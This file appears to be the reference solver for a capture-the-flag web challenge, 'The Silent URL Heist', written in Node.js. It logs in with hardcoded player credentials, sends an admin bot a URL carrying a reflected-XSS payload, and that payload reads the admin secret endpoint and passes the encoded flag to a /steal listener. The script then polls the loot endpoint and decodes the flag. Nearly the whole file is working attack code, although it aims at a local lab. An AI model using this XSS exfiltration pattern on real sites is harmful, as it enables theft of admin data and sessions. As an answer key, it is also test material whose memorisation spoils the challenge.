#!/usr/bin/env node
/**
 * Reference solver for The Silent URL Heist.
 *
 * Usage:
 *   npm run solve
 *   npm run solve -- http://127.0.0.1:3000
 *   CHALLENGE_URL=https://ctf.example npm run solve
 *
 * The solver logs in with the challenge credentials, reports an encoded
 * reflected-XSS URL to the admin bot, reads the loot from that player's audit
 * log, and prints the flag. It never touches the real student portal.
 */

const baseUrl = process.env.CHALLENGE_URL || process.env.BASE_URL ||
  process.argv[2] || 'http://127.0.0.1:3000';
const origin = new URL(baseUrl).origin;
const playerUsername = process.env.PLAYER_USERNAME || 'curiousjalvin';
const playerPassword = process.env.PLAYER_PASSWORD || 'aduhenakbanget!';

const payload = "<script>fetch('/api/admin/secret').then(r=>r.json()).then(d=>fetch('/steal?data='+encodeURIComponent(btoa(d.flag))))</script>";
const reportUrl = origin + '/search?q=' + encodeURIComponent(payload);
const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));

function log(...parts) {
  console.log('[solve]', ...parts);
}

async function login() {
  const response = await fetch(origin + '/login', {
    method: 'POST',
    redirect: 'manual',
    headers: { 'content-type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ username: playerUsername, password: playerPassword }),
  });
  const cookie = (response.headers.get('set-cookie') || '').split(';')[0];
  if (!cookie.startsWith('player=')) {
    throw new Error('Login failed. Check PLAYER_USERNAME and PLAYER_PASSWORD, or the credentials in the challenge description.');
  }
  log(`Logged in as ${playerUsername}.`);
  return cookie;
}

async function report(cookie) {
  log('Reporting an encoded /search URL to the admin bot...');
  const response = await fetch(origin + '/api/report-admin', {
    method: 'POST',
    headers: { cookie, 'content-type': 'application/json' },
    body: JSON.stringify({ url: reportUrl }),
  });
  const data = await response.json().catch(() => ({}));
  if (!response.ok) {
    const retry = response.headers.get('retry-after');
    throw new Error(data.message || `Report failed with HTTP ${response.status}.` +
      (retry ? ` Retry after ${retry}s.` : ''));
  }
  log(data.message || 'Admin visited the report.');
}

async function waitForLoot(cookie, timeoutMs = 20000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const response = await fetch(origin + '/api/loot', { headers: { cookie } });
    if (!response.ok) throw new Error(`Listener returned HTTP ${response.status}.`);
    const entries = await response.json();
    if (entries.length) return entries;
    await sleep(250);
  }
  throw new Error('No loot arrived before the timeout. Check that Chrome/Chromium is available to the bot.');
}

function decodeFlag(entries) {
  for (const entry of entries) {
    const decoded = Buffer.from(entry.data, 'base64').toString('utf8').trim();
    try {
      const parsed = JSON.parse(decoded);
      if (typeof parsed.flag === 'string') return parsed.flag;
      if (typeof parsed.secret === 'string') return parsed.secret;
    } catch {
      // The payload sent a plain string rather than JSON.
    }
    if (decoded.startsWith('{') && decoded.endsWith('}')) return decoded;
    // Accept common prefixed flags such as CTF{...} as well as brace-only flags.
    const match = decoded.match(/[A-Za-z0-9_]+\{[^}]+\}|\{[^}]+\}/);
    if (match) return match[0];
  }
  throw new Error('Loot arrived, but it did not contain a flag.');
}

try {
  log(`Target: ${origin}`);
  const cookie = await login();
  await report(cookie);
  const entries = await waitForLoot(cookie);
  log(`Received ${entries.length} listener entr${entries.length === 1 ? 'y' : 'ies'}.`);
  const flag = decodeFlag(entries);
  log(`Captured flag: ${flag}`);
  process.exitCode = 0;
} catch (error) {
  const hint = error.cause?.code === 'ECONNREFUSED'
    ? ' Is the challenge running? Start it with `npm start` first.'
    : '';
  console.error('[solve] Failed:', error.message + hint);
  process.exitCode = 1;
}
